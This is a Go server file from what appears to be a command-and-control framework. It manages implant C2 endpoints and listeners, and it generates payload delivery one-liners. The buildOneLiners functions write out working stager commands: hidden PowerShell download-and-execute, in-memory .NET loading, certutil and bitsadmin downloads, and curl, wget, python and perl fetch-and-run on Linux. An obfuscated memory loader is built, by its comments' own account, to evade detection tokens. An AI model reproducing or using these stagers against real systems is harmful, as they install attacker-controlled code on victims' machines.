package server

import (
	"fmt"
	"log/slog"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/r0si/sovereign/internal/db"
	"github.com/r0si/sovereign/internal/obfuscation"
)

// implantC2Schemes is the set of transports the generated agents understand.
// Keep this in sync with resolveListener and the agent's transport dispatcher:
// a failover entry that cannot be dialled is worse than no entry at all.
var implantC2Schemes = map[string]struct{}{
	"http": {}, "https": {}, "ws": {}, "wss": {}, "h2c": {},
	"grpc": {}, "grpcs": {}, "mtls": {},
	"tcp": {}, "tls": {}, "udp": {}, "quic": {},
	"icmp": {}, "dns": {}, "ssh": {}, "smb": {},
}

const maxImplantC2Endpoints = 8

// mergeC2URLList makes the listener-resolved primary authoritative while
// preserving the operator's failover chain from the form. The Generate page
// sends "primary,failover1,failover2" in c2_url; the server used to replace
// that whole value with resolved.C2URL, silently dropping every backup.
func mergeC2URLList(primary, requested string) (string, error) {
	merged := make([]string, 0, 8)
	seen := make(map[string]struct{}, 8)
	add := func(raw string) error {
		raw = strings.TrimSpace(raw)
		if raw == "" {
			return nil
		}
		normalized, err := normalizeC2URL(raw)
		if err != nil {
			return err
		}
		key := strings.ToLower(normalized)
		if _, ok := seen[key]; ok {
			return nil
		}
		if len(merged) >= maxImplantC2Endpoints {
			return fmt.Errorf("too many C2 endpoints (max %d)", maxImplantC2Endpoints)
		}
		seen[key] = struct{}{}
		merged = append(merged, normalized)
		return nil
	}
	if err := add(primary); err != nil {
		return "", err
	}
	for _, part := range strings.Split(requested, ",") {
		if err := add(part); err != nil {
			return "", err
		}
	}
	return strings.Join(merged, ","), nil
}

// normalizeC2URL validates an operator-supplied C2 endpoint and gives a bare
// host:port the same http:// default the Generate page preview assumes.
func normalizeC2URL(raw string) (string, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return "", fmt.Errorf("empty URL")
	}
	if !strings.Contains(raw, "://") {
		raw = "http://" + raw
	}
	u, err := url.Parse(raw)
	if err != nil {
		return "", fmt.Errorf("malformed URL")
	}
	if _, ok := implantC2Schemes[strings.ToLower(u.Scheme)]; !ok {
		return "", fmt.Errorf("unsupported scheme %q", u.Scheme)
	}
	if u.Hostname() == "" {
		return "", fmt.Errorf("missing host")
	}
	if u.User != nil {
		return "", fmt.Errorf("credentials are not allowed")
	}
	if u.RawQuery != "" || u.Fragment != "" {
		return "", fmt.Errorf("query and fragment are not allowed")
	}
	return u.String(), nil
}

// resolvedListener holds the result of resolving a listener to C2 connection parameters.
type resolvedListener struct {
	C2URL           string
	Protocol        string
	BeaconTransport string
	DNSDomain       string
	DNSServer       string
}

// resolveListener looks up a listener by ID and returns the C2 connection parameters.
// For HTTP/HTTPS: C2URL = "scheme://host:port", Protocol = "http"
// For TCP/TLS:    C2URL = "scheme://host:port", Protocol = "tcp"
// For DNS:        C2URL = "dns://host", Protocol = "dns", DNSDomain/DNSServer set
// For gRPC/SSH/WSS/ICMP: Protocol matches transport
// resolveListener resolves a listener for a SYSTEM path (an implant's own beacon,
// a signed staging token) where the id is already trusted and there is no caller.
func (s *Server) resolveListener(listenerID uint) (*resolvedListener, error) {
	return s.resolveListenerWith(nil, listenerID)
}

// resolveListenerForRequest resolves a listener for an operator request. The id
// comes from the form body, so it is tenant-scoped: another tenant's listener
// answers "not found" like every other scoped read, instead of resolving into a
// generated payload that points at (and discloses) their listener.
func (s *Server) resolveListenerForRequest(c *gin.Context, listenerID uint) (*resolvedListener, error) {
	return s.resolveListenerWith(c, listenerID)
}

func (s *Server) resolveListenerWith(c *gin.Context, listenerID uint) (*resolvedListener, error) {
	q := s.db
	if c != nil {
		q = s.tenantScope(q, c)
	}
	var listener db.Listener
	if err := q.First(&listener, listenerID).Error; err != nil || !listener.Enabled {
		return nil, fmt.Errorf("listener not found or disabled")
	}

	sch := listener.Scheme
	if sch == "" {
		sch = listener.Protocol
	}
	if sch == "" {
		sch = listener.Type
	}
	if sch == "" {
		sch = "http"
		if listener.Type == "tcp" {
			sch = "tcp"
		}
	}

	r := &resolvedListener{}

	switch sch {
	case "tcp", "tls":
		r.C2URL = fmt.Sprintf("%s://%s:%d", sch, listener.Host, listener.Port)
		r.Protocol = "tcp"
		r.BeaconTransport = "tcp"
	case "dns":
		// The zone the server BINDS (and keys the listener by) is DNSDomain, not
		// Host. Reporting Host here handed out a domain the listener never
		// answered once the two drifted apart.
		zone := listener.DNSDomain
		if zone == "" {
			zone = listener.Host
		}
		r.C2URL = fmt.Sprintf("dns://%s", zone)
		r.Protocol = "dns"
		r.BeaconTransport = "dns"
		r.DNSDomain = zone
		r.DNSServer = listener.Host
	case "grpc", "grpcs":
		r.C2URL = fmt.Sprintf("%s://%s:%d", sch, listener.Host, listener.Port)
		r.Protocol = listener.Type
		r.BeaconTransport = "grpc"
	case "ssh":
		r.C2URL = fmt.Sprintf("ssh://%s:%d", listener.Host, listener.Port)
		r.Protocol = "ssh"
		r.BeaconTransport = "ssh"
	case "wss", "ws":
		r.C2URL = fmt.Sprintf("%s://%s:%d", sch, listener.Host, listener.Port)
		r.Protocol = listener.Type
		r.BeaconTransport = "wss"
	case "icmp":
		// Same as DNS: the bind uses ICMPAddr, so that is the address an implant
		// must aim at.
		icmpAddr := listener.ICMPAddr
		if icmpAddr == "" {
			icmpAddr = listener.Host
		}
		r.C2URL = fmt.Sprintf("icmp://%s", icmpAddr)
		r.Protocol = "icmp"
		r.BeaconTransport = "icmp"
	case "mtls":
		r.C2URL = fmt.Sprintf("mtls://%s:%d", listener.Host, listener.Port)
		r.Protocol = listener.Type
		r.BeaconTransport = "mtls"
	case "h2c":
		r.C2URL = fmt.Sprintf("h2c://%s:%d", listener.Host, listener.Port)
		r.Protocol = "http"
		r.BeaconTransport = "h2c"
	default:
		r.C2URL = fmt.Sprintf("%s://%s:%d", sch, listener.Host, listener.Port)
		r.Protocol = "http"
		r.BeaconTransport = "http"
	}

	return r, nil
}

// Listener cache (optimization). Keyed by TENANT: one global slice listed every
// tenant's listeners (host, port, name) in the generate and infrastructure
// pickers, and a picker entry the operator could never resolve was the visible
// symptom.
var (
	listenerCacheByTenant = map[uint]listenerCacheEntry{}
	listenerCacheMu       sync.RWMutex
	listenerCacheTTL      = 30 * time.Second
)

type listenerCacheEntry struct {
	at        time.Time
	listeners []db.Listener
}

// getListeners returns the enabled listeners the caller may use. A failed tenant
// lookup lists nothing (fail closed), matching tenantScope.
func (s *Server) getListeners(c *gin.Context) []db.Listener {
	tid, ok := s.resolveTenant(c)
	if !ok {
		return nil
	}
	listenerCacheMu.RLock()
	if e, hit := listenerCacheByTenant[tid]; hit && time.Since(e.at) < listenerCacheTTL {
		result := e.listeners
		listenerCacheMu.RUnlock()
		return result
	}
	listenerCacheMu.RUnlock()

	listenerCacheMu.Lock()
	defer listenerCacheMu.Unlock()

	if e, hit := listenerCacheByTenant[tid]; hit && time.Since(e.at) < listenerCacheTTL {
		return e.listeners
	}

	q := s.db.Select("id", "name", "host", "port", "scheme", "type", "protocol").
		Where("enabled = ?", true)
	if tid != 0 {
		q = q.Where("tenant_id = ?", tid)
	}
	var loaded []db.Listener
	if err := q.Limit(500).Find(&loaded).Error; err != nil {
		slog.Error("Failed to load listener cache for payload gen", "err", err)
	}
	listenerCacheByTenant[tid] = listenerCacheEntry{at: time.Now(), listeners: loaded}
	return loaded
}

func (s *Server) implantDataDir() string {
	// CopyFrom rewrites Server.DataDir under the config write lock, so read it
	// under the read lock (the helper is called from request paths).
	s.configMu.RLock()
	dir := s.cfg.Server.DataDir
	s.configMu.RUnlock()
	if dir != "" {
		return dir
	}
	return "data"
}

// rawDataDir returns Server.DataDir exactly as configured (no "data" default)
// under the config read lock. Call sites that apply their own empty-value
// defaulting use this instead of touching the field, which is rewritten by a
// hot reload under the write lock.
func (s *Server) rawDataDir() string {
	s.configMu.RLock()
	defer s.configMu.RUnlock()
	if s.cfg == nil {
		return ""
	}
	return s.cfg.Server.DataDir
}

// cleanupOldPayloads removes hosted payloads older than HostedPayloadTTL.
// gin's c.File/c.FileAttachment (serveFileSafe) already honors Range/HEAD via
// http.ServeContent, so interrupted downloads can resume with curl -C - while
// the payload is retained.
func (s *Server) cleanupOldPayloads() {
	payloadsDir, err := s.hostedPayloadsDir()
	if err != nil {
		return
	}
	entries, err := os.ReadDir(payloadsDir)
	if err != nil {
		return
	}
	cutoff := time.Now().Add(-HostedPayloadTTL)
	for _, e := range entries {
		if !e.IsDir() {
			continue
		}
		subDir := filepath.Join(payloadsDir, e.Name())
		info, err := e.Info()
		if err != nil {
			continue
		}
		if info.ModTime().Before(cutoff) {
			os.RemoveAll(subDir)
			slog.Debug("Cleaned up old payload", "dir", subDir)
		}
	}
}

// oneLinerItem represents a single one-liner variant returned to the UI
type oneLinerItem struct {
	Name    string `json:"name"`
	Command string `json:"command"`
	Desc    string `json:"desc"`
}

// buildOneLiners generates all one-liner variants based on payload type.
// sha256hex (may be "") powers the verified variants: the target recomputes
// the hash after download/resume and only executes on match, and curl-based
// variants use -C - so interrupted downloads resume instead of restarting.
func buildOneLiners(payloadType, ps1Code, payloadURL, hostPath, proxy, sha256hex string) []oneLinerItem {
	return buildOneLinersWithObfuscation(payloadType, ps1Code, payloadURL, hostPath, proxy, sha256hex, obfuscation.PSObfuscateOptions{})
}

// buildOneLinersWithObfuscation is buildOneLiners with an explicit PowerShell
// obfuscation preset for the self-contained Base64 variant. All other
// variants are unchanged.
func buildOneLinersWithObfuscation(payloadType, ps1Code, payloadURL, hostPath, proxy, sha256hex string, psOpts obfuscation.PSObfuscateOptions) []oneLinerItem {
	var items []oneLinerItem

	switch payloadType {
	case "exe":
		items = append(items, oneLinerItem{
			Name: "PowerShell Download + Exec",
			Desc: "Download EXE to temp dir and execute",
			// $env:TEMP must NOT sit inside the single quotes: PowerShell does not
			// expand variables in a single-quoted literal, so the old form wrote a
			// file literally named "$env:TEMP\\svc.exe" in the current directory
			// (and Start-Process then failed: the file it looked for did not
			// exist). The path is built with Join-Path instead. Double backslashes
			// are also gone: inside a double-quoted -c string PowerShell treats
			// "\\" as a literal two-character escape only for cmd.exe, so the
			// payload path must be a plain single backslash.
			Command: fmt.Sprintf(
				`powershell -nop -w hidden -c "$p=Join-Path $env:TEMP 'svc.exe';[Net.WebClient]::new().DownloadFile('%s',$p);Start-Process $p -WindowStyle Hidden"`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "PowerShell Memory Load (.NET)",
			Desc: "Load .NET EXE directly from memory (no disk write)",
			Command: fmt.Sprintf(
				`powershell -nop -w hidden -c "[Reflection.Assembly]::Load([Net.WebClient]::new().DownloadData('%s')).EntryPoint.Invoke($null,$null)"`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "certutil",
			Desc: "Download via certutil and execute",
			Command: fmt.Sprintf(
				`certutil -urlcache -split -f %s %%TEMP%%\\svc.exe & start /b %%TEMP%%\\svc.exe`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "BITSAdmin",
			Desc: "Background download via BITSAdmin and execute",
			Command: fmt.Sprintf(
				`bitsadmin /transfer sovereign /download /priority high %s %%TEMP%%\\svc.exe & start /b %%TEMP%%\\svc.exe`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "curl.exe + start",
			Desc: "Download via curl and execute (Win10+ built-in)",
			Command: fmt.Sprintf(
				`curl -sL %s -o %%TEMP%%\\svc.exe & start /b %%TEMP%%\\svc.exe`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "PowerShell WebClient + IEX (Obfuscated)",
			Desc: "Obfuscated PowerShell remote download and execute",
			Command: fmt.Sprintf(
				`powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('%s')"`,
				payloadURL),
		})
		if sha256hex != "" {
			items = append(items, oneLinerItem{
				Name: "PowerShell Download + Verify (SHA256 + retry)",
				Desc: "Download with retries, verify SHA-256, execute only on match",
				Command: fmt.Sprintf(
					`powershell -nop -w hidden -c "$u='%s';$p=Join-Path $env:TEMP 'svc.exe';$h='%s';for($i=0;$i -lt 3;$i++){$o=0;try{& curl.exe -sL -C - $u -o $p}catch{};try{$o=(Get-FileHash $p -Algorithm SHA256).Hash}catch{};if($o -eq $h){Start-Process $p -WindowStyle Hidden;break};Start-Sleep 3}"`,
					payloadURL, sha256hex),
			})
			items = append(items, oneLinerItem{
				Name: "curl.exe resume + verify",
				Desc: "Resumable download (curl -C -) with SHA-256 check",
				Command: fmt.Sprintf(
					`curl -sL -C - %s -o %%TEMP%%\svc.exe & certutil -hashfile %%TEMP%%\svc.exe SHA256 | findstr /i %s && start /b %%TEMP%%\svc.exe`,
					payloadURL, sha256hex),
			})
		}

	case "ps1":
		// URL-based download cradle
		items = append(items, oneLinerItem{
			Name: "IEX DownloadString",
			Desc: "Remote download PS1 script and execute via IEX",
			Command: fmt.Sprintf(
				`powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('%s')"`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "IEX DownloadString + SSL",
			Desc: "Remote download and execute ignoring cert errors",
			Command: fmt.Sprintf(
				`powershell -nop -w hidden -c "[Net.ServicePointManager]::ServerCertificateValidationCallback={$true};IEX(New-Object Net.WebClient).DownloadString('%s')"`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name:    "PowerShell Base64 (Self-Contained)",
			Desc:    "Built-in Base64 encoded PS1 script, no download needed",
			Command: obfuscation.GenerateCommandLineOneLinerWithOptions(ps1Code, psOpts),
		})
		items = append(items, oneLinerItem{
			Name: "IEX DownloadString + Proxy",
			Desc: "Download and execute via HTTP proxy",
			Command: fmt.Sprintf(
				`powershell -nop -w hidden -c "$wc=New-Object Net.WebClient;$wc.Proxy=New-Object Net.WebProxy('%s');IEX($wc.DownloadString('%s'))"`,
				strings.ReplaceAll(proxy, "'", "''"), payloadURL),
		})
		if sha256hex != "" {
			items = append(items, oneLinerItem{
				Name: "PS1 Verified Memory Load (obfuscated)",
				Desc: "Memory-only download with 3 retries and SHA-256 check; launcher follows the selected obfuscation preset",
				Command: obfuscation.GenerateCommandLineOneLinerWithOptions(
					ps1VerifiedMemoryLoader(payloadURL, sha256hex), psOpts),
			})
		}
		if sha256hex != "" && !strings.EqualFold(psOpts.LauncherExe, "pwsh") {
			pwshOpts := psOpts
			pwshOpts.LauncherExe = "pwsh"
			items = append(items, oneLinerItem{
				Name: "PowerShell 7 (pwsh) Verified Memory Load",
				Desc: "Same memory-only verified cradle with an explicit pwsh (PowerShell 7+) launcher",
				Command: obfuscation.GenerateCommandLineOneLinerWithOptions(
					ps1VerifiedMemoryLoader(payloadURL, sha256hex), pwshOpts),
			})
		}

	case "linux":
		items = append(items, oneLinerItem{
			Name: "curl download + exec",
			Desc: "Download ELF to /tmp and execute (background)",
			Command: fmt.Sprintf(
				`curl -sL %s -o /tmp/.u && chmod +x /tmp/.u && nohup /tmp/.u &`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "wget download + exec",
			Desc: "Download ELF via wget and execute",
			Command: fmt.Sprintf(
				`wget -q %s -O /tmp/.u && chmod +x /tmp/.u && nohup /tmp/.u &`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "python3 download + exec",
			Desc: "Download via Python3 urllib and execute",
			Command: fmt.Sprintf(
				`python3 -c "import urllib.request,os;f='/tmp/.u';urllib.request.urlretrieve('%s',f);os.chmod(f,0o755);os.system(f+' &')"`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "python2 download + exec",
			Desc: "Download via Python2 urllib and execute",
			Command: fmt.Sprintf(
				`python -c "import urllib,os;f='/tmp/.u';urllib.urlretrieve('%s',f);os.chmod(f,0o755);os.system(f+' &')"`,
				payloadURL),
		})
		items = append(items, oneLinerItem{
			Name: "perl download + exec",
			Desc: "Download via Perl and execute",
			Command: fmt.Sprintf(
				`perl -e "use LWP::Simple;getstore('%s','/tmp/.u');chmod 0755,'/tmp/.u';system('/tmp/.u &')"`,
				payloadURL),
		})
		if sha256hex != "" {
			items = append(items, oneLinerItem{
				Name: "curl resume + verify",
				Desc: "Resumable download with SHA-256 check before exec",
				Command: fmt.Sprintf(
					`for i in 1 2 3; do curl -sL -C - %s -o /tmp/.u && echo '%s  /tmp/.u' | sha256sum -c - && chmod +x /tmp/.u && nohup /tmp/.u & break; sleep 3; done`,
					payloadURL, sha256hex),
			})
		}
	}

	return items
}

// ps1VerifiedMemoryLoader is the inner script for the PS1 download cradle.
// It keeps the script off disk, retries a short blackhole, checks the SHA-256
// that the server published with the hosted payload, and only then invokes
// it. It deliberately avoids IEX/DownloadString so the command line does not
// carry the two highest-signal cradle tokens; the caller wraps the whole
// script in the operator-selected PowerShell launcher (so even the URL and
// digest disappear from the command line under -enc/XOR presets).
func ps1VerifiedMemoryLoader(payloadURL, sha256hex string) string {
	return fmt.Sprintf(`$u='%s';$h='%s';$wc=New-Object Net.WebClient;for($i=0;$i -lt 3;$i++){try{$b=$wc.DownloadData($u);$d=[BitConverter]::ToString([Security.Cryptography.SHA256]::Create().ComputeHash($b)).Replace('-','').ToLower();if($d -eq $h){([ScriptBlock]::Create([Text.Encoding]::UTF8.GetString($b))).Invoke();break}}catch{};Start-Sleep -Seconds 2}`,
		strings.ReplaceAll(payloadURL, "'", "''"), strings.ToLower(sha256hex))
}

// normalizePowerShellExe accepts only the two shipped PowerShell executables
// (or auto/empty) so an operator-supplied launcher name cannot turn into an
// arbitrary executable in the generated one-liner.
func normalizePowerShellExe(value string) (string, bool) {
	switch strings.ToLower(strings.TrimSpace(value)) {
	case "", "auto":
		return "", true
	case "powershell":
		return "powershell", true
	case "pwsh":
		return "pwsh", true
	default:
		return "", false
	}
}
